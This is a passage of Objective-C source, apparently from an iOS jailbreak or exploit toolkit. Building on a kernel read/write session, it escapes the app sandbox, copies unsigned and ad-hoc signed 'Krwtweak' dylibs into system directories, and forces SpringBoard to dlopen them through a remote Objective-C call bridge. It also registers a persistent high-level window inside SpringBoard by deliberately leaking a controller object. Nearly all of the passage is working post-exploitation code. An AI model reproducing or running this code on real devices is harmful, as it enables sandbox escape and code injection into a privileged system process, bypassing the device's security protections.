        BOOL dlOK = r_last_call_ok() ? YES : NO;
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] class lookup fallback dlopen(SpringBoardServices)=0x%llx call_ok=%d",
            (unsigned long long)handle, dlOK ? 1 : 0]);
        r_free(pathBuf);
    }
    nameBuf = r_alloc_str(clsName);
    if (nameBuf) {
        cls = r_dlsym_call(R_TIMEOUT, "objc_getClass", nameBuf,
                           0, 0, 0, 0, 0, 0, 0);
        callOK = r_last_call_ok() ? YES : NO;
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] class lookup after dlopen r_dlsym_call(\"objc_getClass\", \"%s\")=0x%llx call_ok=%d",
            clsName, (unsigned long long)cls, callOK ? 1 : 0]);
        r_free(nameBuf);
    }
    if (cls) {
        if (outCls) *outCls = cls;
        return YES;
    }
    return NO;
}

// Calls
//   SBSAccessibilityWindowHostingController
//     -registerWindowWithContextID:(unsigned int)ctx atLevel:(double)level
// inside SpringBoard through Cyanide's unmodified remote_objc bridge:
//   ctrlCls = r_class("SBSAccessibilityWindowHostingController")
//   ctrl = [[ctrlCls alloc] init]               (kept alive in SpringBoard)
//   sig = [ctrl methodSignatureForSelector:sel] (fallback "v@:Id")
//   inv = [NSInvocation invocationWithMethodSignature:sig] (retained)
//   malloc/calloc two 16-byte buffers in SpringBoard, remote_write the
//   zero-extended uint32 context id and the double bit pattern, read them back
//   setTarget:/setSelector:/setArgument:atIndex: 2 and 3
//   invoke on SpringBoard's main thread via r_msg2_main(inv, "invoke")
//   (fallback r_msg2(inv, "invoke") off-main if main dispatch fails)
// The double argument cannot go through r_msg2's x-register arguments, hence
// NSInvocation + setArgument: pointers exactly like TrollSpeed does locally.
static void KRECyanideRunHostedRegisterOp(unsigned int contextId,
                                          KRECyanideHostedOpInfo *info,
                                          BOOL *okOut,
                                          NSString **detailOut) {
    const double level = 10000010.0;
    uint64_t ctrlCls = 0, ctrl = 0, sel = 0, sig = 0, sigRetainedValue = 0;
    uint64_t invCls = 0, inv = 0, invRetainedValue = 0;
    uint64_t bufCtx = 0, bufLevel = 0;
    BOOL sigRetained = NO, invRetained = NO;
    BOOL clsFound = NO, allocOK = NO, initOK = NO;
    BOOL respondsRegister = NO, respondsUnregister = NO;
    BOOL selOK = NO, sigOK = NO, invOK = NO, buffersOK = NO;
    BOOL setTargetOK = NO, setSelectorOK = NO;
    BOOL setArgCtxOK = NO, setArgLevelOK = NO;
    BOOL invokeMainOK = NO, invokeMainSent = NO;
    BOOL invokeFallbackTried = NO, invokeFallbackOK = NO, invokeOK = NO;
    NSString *sigSource = @"none";
    NSString *invokeMode = @"none";
    NSString *failReason = nil;
    NSString *detail = nil;
    BOOL ok = NO;
    uint64_t numberOfArguments = 0, methodReturnLength = 0;

    if (info) memset(info, 0, sizeof(*info));
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[hosted] op === registerWindowWithContextID:atLevel: begin context_id=0x%08x level=%.1f ===",
        contextId, level]);

    clsFound = KRECyanideHostedLookupClass(
        "SBSAccessibilityWindowHostingController", &ctrlCls);
    if (info) info->ctrlCls = ctrlCls;
    if (!clsFound) {
        failReason = @"SBSAccessibilityWindowHostingController not found in SpringBoard";
        goto finish;
    }

    {
        uint64_t alloc = r_msg2(ctrlCls, "alloc", 0, 0, 0, 0);
        BOOL allocCallOK = r_last_call_ok() ? YES : NO;
        allocOK = (alloc != 0) && allocCallOK;
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] op step2 ctrl_cls=0x%llx alloc=0x%llx call_ok=%d",
            (unsigned long long)ctrlCls, (unsigned long long)alloc,
            allocCallOK ? 1 : 0]);
        if (alloc) {
            ctrl = r_msg2(alloc, "init", 0, 0, 0, 0);
            initOK = (ctrl != 0) && r_last_call_ok();
            KRECyanideMinimalLogLine([NSString stringWithFormat:
                @"[hosted] op step3 ctrl=0x%llx init_ok=%d (leaked +1 on purpose: controller stays alive in SpringBoard so the registration persists after the session stops)",
                (unsigned long long)ctrl, initOK ? 1 : 0]);
        }
    }
    if (info) info->ctrl = ctrl;
    if (!initOK) {
        failReason = @"alloc/init of SBSAccessibilityWindowHostingController failed";
        goto finish;
    }

    respondsRegister = r_responds(ctrl, "registerWindowWithContextID:atLevel:") ? YES : NO;
    respondsUnregister = r_responds(ctrl, "unregisterWindowWithContextID:") ? YES : NO;
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[hosted] op step4 responds registerWindowWithContextID:atLevel:=%d unregisterWindowWithContextID:=%d",
        respondsRegister ? 1 : 0, respondsUnregister ? 1 : 0]);
    if (!respondsRegister) {
        failReason = @"controller does not respond to registerWindowWithContextID:atLevel:";
        goto finish;
    }

    sel = r_sel("registerWindowWithContextID:atLevel:");
    selOK = (sel != 0) && r_last_call_ok();
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[hosted] op step5 selector=0x%llx ok=%d",
        (unsigned long long)sel, selOK ? 1 : 0]);
    if (!selOK) {
        failReason = @"sel_registerName(registerWindowWithContextID:atLevel:) failed";
        goto finish;
    }

    sig = r_msg2(ctrl, "methodSignatureForSelector:", sel, 0, 0, 0);
    BOOL sigCallOK = r_last_call_ok() ? YES : NO;
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[hosted] op step6 methodSignatureForSelector -> 0x%llx call_ok=%d",
        (unsigned long long)sig, sigCallOK ? 1 : 0]);
    if (sig && sigCallOK) {
        sigSource = @"methodSignatureForSelector";
    } else {
        sig = 0;
        uint64_t msgSigCls = r_class("NSMethodSignature");
        BOOL msgSigClsOK = (msgSigCls != 0) && r_last_call_ok();
        uint64_t typesBuf = r_alloc_str("v@:Id");
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] op step6b fallback NSMethodSignature=0x%llx call_ok=%d types_buf=0x%llx",
            (unsigned long long)msgSigCls, msgSigClsOK ? 1 : 0,
            (unsigned long long)typesBuf]);
        if (msgSigClsOK && typesBuf) {
            uint64_t fallbackSig = r_msg2(msgSigCls,
                                          "signatureWithObjCTypes:",
                                          typesBuf, 0, 0, 0);
            BOOL fallbackOK = r_last_call_ok() ? YES : NO;
            KRECyanideMinimalLogLine([NSString stringWithFormat:
                @"[hosted] op step6b signatureWithObjCTypes(\"v@:Id\") -> 0x%llx call_ok=%d",
                (unsigned long long)fallbackSig, fallbackOK ? 1 : 0]);
            if (fallbackSig && fallbackOK) {
                sig = fallbackSig;
                sigSource = @"signatureWithObjCTypes:v@:Id";
                if (info) info->sigFromFallback = YES;
            }
        }
        if (typesBuf) r_free(typesBuf);
    }
    sigOK = (sig != 0);
    if (!sigOK) {
        failReason = @"no NSMethodSignature for registerWindowWithContextID:atLevel:";
        goto finish;
    }

    {
        sigRetainedValue = r_msg2(sig, "retain", 0, 0, 0, 0);
        BOOL retainOK = (sigRetainedValue != 0) && r_last_call_ok();
        if (retainOK) {
            sig = sigRetainedValue;
            sigRetained = YES;
        }
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] op step6c sig=0x%llx sig_source=%@ retain=0x%llx retain_ok=%d",
            (unsigned long long)sig, sigSource,
            (unsigned long long)sigRetainedValue, retainOK ? 1 : 0]);
    }
    numberOfArguments = r_msg2(sig, "numberOfArguments", 0, 0, 0, 0);
    BOOL nArgsOK = r_last_call_ok() ? YES : NO;
    methodReturnLength = r_msg2(sig, "methodReturnLength", 0, 0, 0, 0);
    BOOL retLenOK = r_last_call_ok() ? YES : NO;
    if (info) {
        info->numberOfArguments = numberOfArguments;
        info->methodReturnLength = methodReturnLength;
    }
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[hosted] op step6d sig numberOfArguments=%llu call_ok=%d methodReturnLength=%llu call_ok=%d (expect 4 / 0 for v@:Id)",
        (unsigned long long)numberOfArguments, nArgsOK ? 1 : 0,
        (unsigned long long)methodReturnLength, retLenOK ? 1 : 0]);

    invCls = r_class("NSInvocation");
    BOOL invClsOK = (invCls != 0) && r_last_call_ok();
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[hosted] op step7 NSInvocation=0x%llx call_ok=%d",
        (unsigned long long)invCls, invClsOK ? 1 : 0]);
    if (!invClsOK) {
        failReason = @"NSInvocation class lookup failed";
        goto finish;
    }

    inv = r_msg2(invCls, "invocationWithMethodSignature:", sig, 0, 0, 0);
    BOOL invCallOK = r_last_call_ok() ? YES : NO;
    invOK = (inv != 0) && invCallOK;
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[hosted] op step7b invocationWithMethodSignature -> 0x%llx call_ok=%d",
        (unsigned long long)inv, invCallOK ? 1 : 0]);
    if (!invOK) {
        failReason = @"invocationWithMethodSignature: failed";
        goto finish;
    }
    {
        invRetainedValue = r_msg2(inv, "retain", 0, 0, 0, 0);
        BOOL retainOK = (invRetainedValue != 0) && r_last_call_ok();
        if (retainOK) {
            inv = invRetainedValue;
            invRetained = YES;
        }
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] op step7c inv=0x%llx retain=0x%llx retain_ok=%d",
            (unsigned long long)inv, (unsigned long long)invRetainedValue,
            retainOK ? 1 : 0]);
    }

    bufCtx = r_dlsym_call(R_TIMEOUT, "calloc", 1, 16, 0, 0, 0, 0, 0, 0);
    BOOL bufCtxCallOK = (bufCtx != 0) && r_last_call_ok();
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[hosted] op step8 calloc ctx_buf=0x%llx call_ok=%d",
        (unsigned long long)bufCtx, bufCtxCallOK ? 1 : 0]);
    bufLevel = r_dlsym_call(R_TIMEOUT, "calloc", 1, 16, 0, 0, 0, 0, 0, 0);
    BOOL bufLevelCallOK = (bufLevel != 0) && r_last_call_ok();
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[hosted] op step8 calloc level_buf=0x%llx call_ok=%d",
        (unsigned long long)bufLevel, bufLevelCallOK ? 1 : 0]);
    if (!bufCtx || !bufLevel || !bufCtxCallOK || !bufLevelCallOK) {
        failReason = @"remote calloc for invocation arguments failed";
        goto finish;
    }

    {
        uint64_t ctxBits = (uint64_t)contextId;
        uint64_t levelBits = 0;
        memcpy(&levelBits, &level, sizeof(levelBits));
        BOOL writeCtxOK = remote_write(bufCtx, &ctxBits, sizeof(ctxBits)) ? YES : NO;
        BOOL writeLevelOK = remote_write(bufLevel, &levelBits, sizeof(levelBits)) ? YES : NO;
        uint64_t ctxRead = 0, levelRead = 0;
        BOOL readCtxOK = remote_read(bufCtx, &ctxRead, sizeof(ctxRead)) ? YES : NO;
        BOOL readLevelOK = remote_read(bufLevel, &levelRead, sizeof(levelRead)) ? YES : NO;
        BOOL ctxMatch = readCtxOK &&
            (uint32_t)(ctxRead & 0xffffffffULL) == contextId;
        BOOL levelMatch = readLevelOK && levelRead == levelBits;
        buffersOK = writeCtxOK && writeLevelOK && ctxMatch && levelMatch;
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] op step8b arg buffers ctx_bits=0x%016llx level_bits=0x%016llx write_ctx=%d write_level=%d read_ctx=%d readback_ctx=0x%016llx ctx_match=%d read_level=%d readback_level=0x%016llx level_match=%d",
            (unsigned long long)ctxBits, (unsigned long long)levelBits,
            writeCtxOK ? 1 : 0, writeLevelOK ? 1 : 0,
            readCtxOK ? 1 : 0, (unsigned long long)ctxRead, ctxMatch ? 1 : 0,
            readLevelOK ? 1 : 0, (unsigned long long)levelRead,
            levelMatch ? 1 : 0]);
    }
    if (!buffersOK) {
        failReason = @"remote argument buffer write/readback failed";
        goto finish;
    }

    r_msg2(inv, "setTarget:", ctrl, 0, 0, 0);
    setTargetOK = r_last_call_ok() ? YES : NO;
    r_msg2(inv, "setSelector:", sel, 0, 0, 0);
    setSelectorOK = r_last_call_ok() ? YES : NO;
    r_msg2(inv, "setArgument:atIndex:", bufCtx, 2, 0, 0);
    setArgCtxOK = r_last_call_ok() ? YES : NO;
    r_msg2(inv, "setArgument:atIndex:", bufLevel, 3, 0, 0);
    setArgLevelOK = r_last_call_ok() ? YES : NO;
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[hosted] op step9 NSInvocation setup ctrl=0x%llx setTarget_ok=%d setSelector_ok=%d setArgument_ctx_index2_ok=%d setArgument_level_index3_ok=%d",
        (unsigned long long)ctrl, setTargetOK ? 1 : 0,
        setSelectorOK ? 1 : 0, setArgCtxOK ? 1 : 0, setArgLevelOK ? 1 : 0]);
    if (!setTargetOK || !setSelectorOK || !setArgCtxOK || !setArgLevelOK) {
        failReason = @"NSInvocation setup (setTarget/setSelector/setArgument) failed";
        goto finish;
    }

    (void)r_msg2_main(inv, "invoke", 0, 0, 0, 0);
    invokeMainOK = r_last_main_ok() ? YES : NO;
    invokeMainSent = r_last_main_sent() ? YES : NO;
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[hosted] op step10 invoke via r_msg2_main(inv, \"invoke\") main_ok=%d main_sent=%d",
        invokeMainOK ? 1 : 0, invokeMainSent ? 1 : 0]);
    if (invokeMainOK) {
        invokeMode = @"main";
        invokeOK = YES;
    } else {
        invokeFallbackTried = YES;
        KRECyanideMinimalLogLine(@"[hosted] op step10b main invoke did not complete; fallback r_msg2(inv, \"invoke\") off-main");
        (void)r_msg2(inv, "invoke", 0, 0, 0, 0);
        invokeFallbackOK = r_last_call_ok() ? YES : NO;
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] op step10b off-main invoke call_ok=%d",
            invokeFallbackOK ? 1 : 0]);
        invokeMode = invokeFallbackOK ? @"off-main-fallback" : @"failed";
        invokeOK = invokeFallbackOK;
    }
    {
        uint64_t ctxRead = 0, levelRead = 0;
        BOOL readC = remote_read(bufCtx, &ctxRead, 8) ? YES : NO;
        BOOL readL = remote_read(bufLevel, &levelRead, 8) ? YES : NO;
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] op step11 after invoke arg buffers read_ctx=%d ctx=0x%016llx read_level=%d level=0x%016llx",
            readC ? 1 : 0, (unsigned long long)ctxRead,
            readL ? 1 : 0, (unsigned long long)levelRead]);
    }
    if (!invokeOK) {
        failReason = @"invoke did not complete (main and off-main fallback failed)";
        goto finish;
    }

finish:;
    if (bufCtx) {
        (void)r_dlsym_call(R_TIMEOUT, "free", bufCtx, 0, 0, 0, 0, 0, 0, 0);
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] op cleanup free(ctx_buf=0x%llx) call_ok=%d",
            (unsigned long long)bufCtx, r_last_call_ok() ? 1 : 0]);
    }
    if (bufLevel) {
        (void)r_dlsym_call(R_TIMEOUT, "free", bufLevel, 0, 0, 0, 0, 0, 0, 0);
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] op cleanup free(level_buf=0x%llx) call_ok=%d",
            (unsigned long long)bufLevel, r_last_call_ok() ? 1 : 0]);
    }
    if (invRetained) {
        (void)r_msg2(inv, "release", 0, 0, 0, 0);
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] op cleanup release(inv=0x%llx) call_ok=%d",
            (unsigned long long)inv, r_last_call_ok() ? 1 : 0]);
        invRetained = NO;
    }
    if (sigRetained) {
        (void)r_msg2(sig, "release", 0, 0, 0, 0);
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[hosted] op cleanup release(sig=0x%llx) call_ok=%d",
            (unsigned long long)sig, r_last_call_ok() ? 1 : 0]);
        sigRetained = NO;
    }

    ok = clsFound && allocOK && initOK && respondsRegister && sigOK && invOK &&
         buffersOK && setTargetOK && setSelectorOK &&
         setArgCtxOK && setArgLevelOK && invokeOK;
    if (ok) {
        gKRWHostedCtrl = ctrl;
        gKRWHostedContextId = contextId;
        gKRWHostedCtrlPID = remote_call_current_pid();
    }
    if (!ok && !failReason.length) {
        failReason = @"hosted registration did not complete";
    }
    if (info) {
        info->clsFound = clsFound;
        info->registerOK = ok;
        info->invokeOK = invokeOK;
        info->invokeMainOK = invokeMainOK;
        info->invokeMainSent = invokeMainSent;
        info->invokeFallbackTried = invokeFallbackTried;
        info->invokeFallbackOK = invokeFallbackOK;
        info->unregisterSupported = respondsUnregister;
    }
    detail = [NSString stringWithFormat:
        @"ctx=0x%08x cls_found=%d ctrl_cls=0x%llx ctrl=0x%llx sig_source=%@ nargs=%llu retlen=%llu invoke_mode=%@ invoke_ok=%d invoke_main_ok=%d invoke_main_sent=%d invoke_offmain_tried=%d invoke_offmain_ok=%d unregister_supported=%d registered=%d%@",
        contextId, clsFound ? 1 : 0,
        (unsigned long long)ctrlCls, (unsigned long long)ctrl,
        sigSource, (unsigned long long)numberOfArguments,
        (unsigned long long)methodReturnLength, invokeMode,
        invokeOK ? 1 : 0, invokeMainOK ? 1 : 0, invokeMainSent ? 1 : 0,
        invokeFallbackTried ? 1 : 0, invokeFallbackOK ? 1 : 0,
        respondsUnregister ? 1 : 0, ok ? 1 : 0,
        ok ? @"" : [@" reason=" stringByAppendingString:failReason ?: @"unknown"]];
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[hosted] op result ok=%d detail=%@", ok ? 1 : 0, detail]);
    if (okOut) *okOut = ok;
    if (detailOut) *detailOut = detail;
}

// ---------------------------------------------------------------------------
// M2: dylib placement + dlopen via Cyanide Duo general session / remote_objc
// ---------------------------------------------------------------------------

// Placement uses Cyanide's own vendored terminus_sbx_escape() (Cyanide
// kexploit/terminus_sbx.m, unmodified), which uses the Cyanide Terminus
// backend KRW and issues/consumes real sandbox extension tokens for "/" and
// "/private/var". The old krw-engine KRESandboxEscape/krw_sandbox.{h,m} is NOT
// used (no krw-engine KRW / layout mixing).
static NSString *KRECyanideVariantBundlePath(NSString *variant) {
    NSString *name = [@"Krwtweak-" stringByAppendingString:variant];
    NSString *path = [[NSBundle mainBundle] pathForResource:name
                                                     ofType:@"dylib"
                                                inDirectory:@"Krwtweak"];
    if (!path.length) {
        path = [[NSBundle mainBundle] pathForResource:name ofType:@"dylib"];
    }
    return path;
}

static BOOL KRECyanidePlaceDylib(NSString *source, NSString *directory,
                                 NSString *fileName, NSString **outPath,
                                 NSString **error) {
    NSFileManager *fm = NSFileManager.defaultManager;
    BOOL isDirectory = NO;
    NSError *fmError = nil;
    if (![fm fileExistsAtPath:directory isDirectory:&isDirectory]) {
        if (![fm createDirectoryAtPath:directory
           withIntermediateDirectories:YES
                            attributes:nil
                                 error:&fmError]) {
            BOOL nowDirectory = NO;
            if (!([fm fileExistsAtPath:directory isDirectory:&nowDirectory] &&
                  nowDirectory)) {
                if (error) *error = [NSString stringWithFormat:
                    @"mkdir %@: %@", directory,
                    fmError.localizedDescription ?: @"unknown error"];
                return NO;
            }
        }
    } else if (!isDirectory) {
        if (error) *error = [NSString stringWithFormat:
            @"%@ exists but is not a directory", directory];
        return NO;
    }
    chmod(directory.fileSystemRepresentation, 0755);
    NSString *destination = [directory stringByAppendingPathComponent:fileName];
    [fm removeItemAtPath:destination error:nil];
    fmError = nil;
    if (![fm copyItemAtPath:source toPath:destination error:&fmError]) {
        if (error) *error = [NSString stringWithFormat:@"copy to %@: %@",
            destination, fmError.localizedDescription ?: @"unknown error"];
        return NO;
    }
    chmod(destination.fileSystemRepresentation, 0644);
    if (access(destination.fileSystemRepresentation, R_OK) != 0) {
        if (error) *error = [NSString stringWithFormat:
            @"%@ is not readable after copy (errno %d %s)",
            destination, errno, strerror(errno)];
        return NO;
    }
    if (outPath) *outPath = destination;
    return YES;
}

// Returns an array of variant records:
//   @{ @"variant": ..., @"source": ..., @"paths": @[ @{label, path}, ... ] }
// All files are placed BEFORE the Duo session is opened so the held SpringBoard
// window contains only the dlopen attempts.
static NSArray<NSDictionary<NSString *, id> *> *
KRECyanidePrepareInjectPayloads(NSString **errorOut) {
    KRECyanideMinimalLogLine(@"[M2] === payload prepare begin (sandbox escape + placement before Duo session) ===");
    if (!kernel_session_ready()) {
        if (errorOut) *errorOut = @"kernel_session_ready() is false; run Step 1 first";
        KRECyanideMinimalLogLine(@"[M2] refused: kernel_session_ready() is false; run Step 1 first");
        return nil;
    }

    BOOL escaped = terminus_sbx_is_escaped() ? YES : NO;
    if (!escaped) {
        NSString *sandboxError = nil;
        uint64_t startNs = KRECyanideNowNs();
        BOOL escapedNow = terminus_sbx_escape(&sandboxError) ? YES : NO;
        escaped = terminus_sbx_is_escaped() ? YES : NO;
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[M2] terminus_sbx_escape=%d is_escaped=%d ms=%.1f error=%@",
            escapedNow ? 1 : 0, escaped ? 1 : 0,
            (double)(KRECyanideNowNs() - startNs) / 1e6,
            sandboxError ?: @"none"]);
    } else {
        KRECyanideMinimalLogLine(@"[M2] terminus_sbx_is_escaped=1 (root file tokens already active)");
    }

    NSString *docs = [NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    if (!docs.length) docs = NSTemporaryDirectory();
    NSArray<NSDictionary<NSString *, NSString *> *> *directories = @[
        @{@"label": @"/private/var/tmp",
          @"path": @"/private/var/tmp/krwtweak-poc"},
        @{@"label": @"/private/var/mobile/Media",
          @"path": @"/private/var/mobile/Media/krwtweak-poc"},
        @{@"label": @"app Documents",
          @"path": [docs stringByAppendingPathComponent:@"krwtweak"]},
        @{@"label": @"/private/var/mobile/Library/Caches",
          @"path": @"/private/var/mobile/Library/Caches/krwtweak-poc"},
    ];

    // adhoc -> codesign-adhoc -> entitled -> unsigned (requested order).
    NSArray<NSString *> *variants = @[
        @"adhoc", @"codesign-adhoc", @"entitled", @"unsigned"
    ];
    NSMutableArray<NSDictionary<NSString *, id> *> *variantRecords =
        [NSMutableArray array];
    for (NSString *variant in variants) {
        NSString *source = KRECyanideVariantBundlePath(variant);
        if (!source.length) {
            KRECyanideMinimalLogLine([NSString stringWithFormat:
                @"[M2] payload variant=%@ MISSING from app bundle Krwtweak/", variant]);
            continue;
        }
        struct stat sourceStat = {0};
        stat(source.fileSystemRepresentation, &sourceStat);
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[M2] payload variant=%@ source=%@ size=%lld",
            variant, source, (long long)sourceStat.st_size]);

        NSMutableArray<NSDictionary<NSString *, NSString *> *> *placed =
            [NSMutableArray array];
        for (NSDictionary<NSString *, NSString *> *dir in directories) {
            NSString *destination = nil;
            NSString *reason = nil;
            BOOL ok = KRECyanidePlaceDylib(source, dir[@"path"],
                                           source.lastPathComponent,
                                           &destination, &reason);
            if (ok && destination.length) {
                [placed addObject:@{@"label": dir[@"label"],
                                    @"path": destination}];
                KRECyanideMinimalLogLine([NSString stringWithFormat:
                    @"[M2] placed variant=%@ [%@] -> %@ readable=1",
                    variant, dir[@"label"], destination]);
            } else {
                KRECyanideMinimalLogLine([NSString stringWithFormat:
                    @"[M2] placement failed variant=%@ [%@] dir=%@ reason=%@",
                    variant, dir[@"label"], dir[@"path"],
                    reason ?: @"unknown error"]);
            }
        }
        if (placed.count) {
            [variantRecords addObject:@{
                @"variant": variant,
                @"source": source,
                @"paths": [placed copy],
            }];
        }
    }

    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M2] payload prepare done: escaped=%d variants_with_paths=%lu",
        escaped ? 1 : 0, (unsigned long)variantRecords.count]);
    if (variantRecords.count == 0) {
        if (errorOut) *errorOut = @"no Krwtweak dylib could be placed in a readable path";
        KRECyanideMinimalLogLine(@"[M2] payload prepare FAILED: no placed paths");
        return nil;
    }
    return [variantRecords copy];
}

static NSString *KRECyanideClassifyDlerror(NSString *text) {
    NSString *lower = text.lowercaseString ?: @"";
    if (!lower.length) return @"empty_dlerror";
    if ([lower containsString:@"no such file"] ||
        [lower containsString:@"cannot open"] ||
        ([lower containsString:@"not found"] && [lower containsString:@"image"])) {
        return @"path_or_image_missing";
    }
    if ([lower containsString:@"code signature"] ||
        [lower containsString:@"signature"] ||
        [lower containsString:@"amfi"] ||
        [lower containsString:@"not valid"] ||
        [lower containsString:@"cs_invalid"]) {
        return @"code_signature";
    }
    if ([lower containsString:@"library validation"] ||
        [lower containsString:@"library not loaded"] ||
        [lower containsString:@"different team"]) {
        return @"library_validation";
    }
    if ([lower containsString:@"sandbox"] ||
        [lower containsString:@"permission denied"] ||
        [lower containsString:@"operation not permitted"]) {
        return @"sandbox_or_permission_denied";
    }
    if ([lower containsString:@"mach-o"] ||
        [lower containsString:@"malformed"] ||
        [lower containsString:@"not a valid"] ||
        [lower containsString:@"architecture"] ||
        [lower containsString:@"cpu type"]) {
        return @"dyld_load_failure";
    }
    return @"other";
}

// Clears dlerror, mallocs+writes the path in SpringBoard, calls
// dlopen(path, RTLD_NOW) through Cyanide's remote_objc r_dlsym_call (which
// routes over the active Duo general session), and reads the full dlerror text
// on failure. Mutates record with return/error/classification.
static void KRECyanideAttemptDlopenPath(NSString *path, NSString *variant,
                                        NSString *label,
                                        NSMutableDictionary<NSString *, id> *record) {
    record[@"path"] = path ?: @"";
    record[@"variant"] = variant ?: @"";
    record[@"label"] = label ?: @"";
    record[@"success"] = @NO;
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M2] dlopen attempt variant=%@ path=%@ [%@]",
        variant, path, label]);
    const char *cpath = path.UTF8String;
    if (!cpath) {
        record[@"dlerror"] = @"path encoding failed";
        record[@"classification"] = @"internal";
        return;
    }
    size_t length = strlen(cpath) + 1;

    // Clear stale dlerror state.
    uint64_t stale = r_dlsym_call(R_TIMEOUT, "dlerror",
                                  0, 0, 0, 0, 0, 0, 0, 0);
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M2] dlerror(clear) -> %@ call_ok=%d",
        KRECyanideHex(stale), r_last_call_ok() ? 1 : 0]);

    uint64_t remoteString = r_dlsym_call(R_TIMEOUT, "malloc", length,
                                         0, 0, 0, 0, 0, 0, 0);
    BOOL mallocOK = r_last_call_ok() ? YES : NO;
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M2] malloc(%zu) -> %@ call_ok=%d",
        length, KRECyanideHex(remoteString), mallocOK ? 1 : 0]);
    if (!mallocOK || !remoteString) {
        NSString *message = [NSString stringWithFormat:
            @"malloc failed (call_ok=%d return=%@)",
            mallocOK ? 1 : 0, KRECyanideHex(remoteString)];
        record[@"dlerror"] = message;
        record[@"classification"] = @"internal";
        KRECyanideMinimalLogLine([NSString stringWithFormat:@"[M2] %@", message]);
        return;
    }

    if (!remote_write(remoteString, cpath, length)) {
        NSString *message = @"remote path write failed";
        record[@"dlerror"] = message;
        record[@"classification"] = @"internal";
        KRECyanideMinimalLogLine([NSString stringWithFormat:@"[M2] %@", message]);
        (void)r_dlsym_call(R_TIMEOUT, "free", remoteString,
                           0, 0, 0, 0, 0, 0, 0);
        return;
    }
    if (length <= 1024) {
        char verify[1024] = {0};
        if (remote_read(remoteString, verify, length)) {
            BOOL matches = memcmp(verify, cpath, length) == 0;
            KRECyanideMinimalLogLine([NSString stringWithFormat:
                @"[M2] path write readback=%@ (%s)",
                matches ? @"OK" : @"MISMATCH", verify]);
            if (!matches) {
                record[@"dlerror"] = @"remote path readback mismatch";
                record[@"classification"] = @"internal";
                (void)r_dlsym_call(R_TIMEOUT, "free", remoteString,
                                   0, 0, 0, 0, 0, 0, 0);
                return;
            }
        } else {
            KRECyanideMinimalLogLine(@"[M2] path write readback failed (remote_read)");
        }
    }

    uint64_t handle = r_dlsym_call(10, "dlopen", remoteString,
                                   2 /* RTLD_NOW */, 0, 0, 0, 0, 0, 0);
    BOOL callOK = r_last_call_ok() ? YES : NO;
    record[@"dlopen_ret"] = KRECyanideHex(handle);
    record[@"call_ok"] = @(callOK);
    KRECyanideMinimalLogLine([NSString stringWithFormat:
        @"[M2] dlopen(path, RTLD_NOW) variant=%@ call_ok=%d return=%@",
        variant, callOK ? 1 : 0, KRECyanideHex(handle)]);
    if (callOK && handle != 0) {
        record[@"success"] = @YES;
        record[@"handle"] = KRECyanideHex(handle);
        KRECyanideMinimalLogLine([NSString stringWithFormat:
            @"[M2] dlopen SUCCESS variant=%@ path=%@ handle=%@ (Krwtweak constructor should run; check KRW-TWEAK 56x56 window)",
            variant, path, KRECyanideHex(handle)]);
        (void)r_dlsym_call(R_TIMEOUT, "free", remoteString,
                           0, 0, 0, 0, 0, 0, 0);
        return;
    }

    NSString *dlerrorText = @"";
    if (!callOK) {
        dlerrorText = @"dlopen remote call did not complete";
        KRECyanideMinimalLogLine([NSString stringWithFormat:@"[M2] %@", dlerrorText]);
    } else {
        uint64_t errorPointer = r_dlsym_call(R_TIMEOUT, "dlerror",
                                             0, 0, 0, 0, 0, 0, 0, 0);
        BOOL dlerrorOK = r_last_call_ok() ? YES : NO;
        if (dlerrorOK && errorPointer) {
            char buffer[2048] = {0};
            BOOL readOK = remote_read_string(errorPointer, buffer,
                                             sizeof(buffer) - 1);
            size_t got = readOK ? strlen(buffer) : 0;
            if (!readOK) {
                size_t chunk = 0;
                int currentPid = remote_call_current_pid();
                while (chunk + 1 < sizeof(buffer)) {
                    size_t step = sizeof(buffer) - 1 - chunk;
                    if (step > 64) step = 64;
                    if (!remote_read(errorPointer + chunk,
                                     buffer + chunk, step)) break;
                    buffer[chunk + step] = 0;
                    if (strlen(buffer) < chunk + step) break;
                    chunk += step;
                }
                got = strlen(buffer);
                KRECyanideMinimalLogLine([NSString stringWithFormat:
                    @"[M2] dlerror remote_read_string failed (pid=%d); fallback len=%zu",
                    currentPid, got]);
            }
            dlerrorText = [NSString stringWithUTF8String:buffer] ?:
                @"(non-UTF8 dlerror)";
            KRECyanideMinimalLogLine([NSString stringWithFormat:
                @"[M2] dlerror ptr=%@ len=%zu -> %@",
                KRECyanideHex(errorPointer), got, dlerrorText]);
        } else {
            dlerrorText = [NSString stringWithFormat:
                @"(dlerror returned NULL; call_ok=%d ptr=%@)",
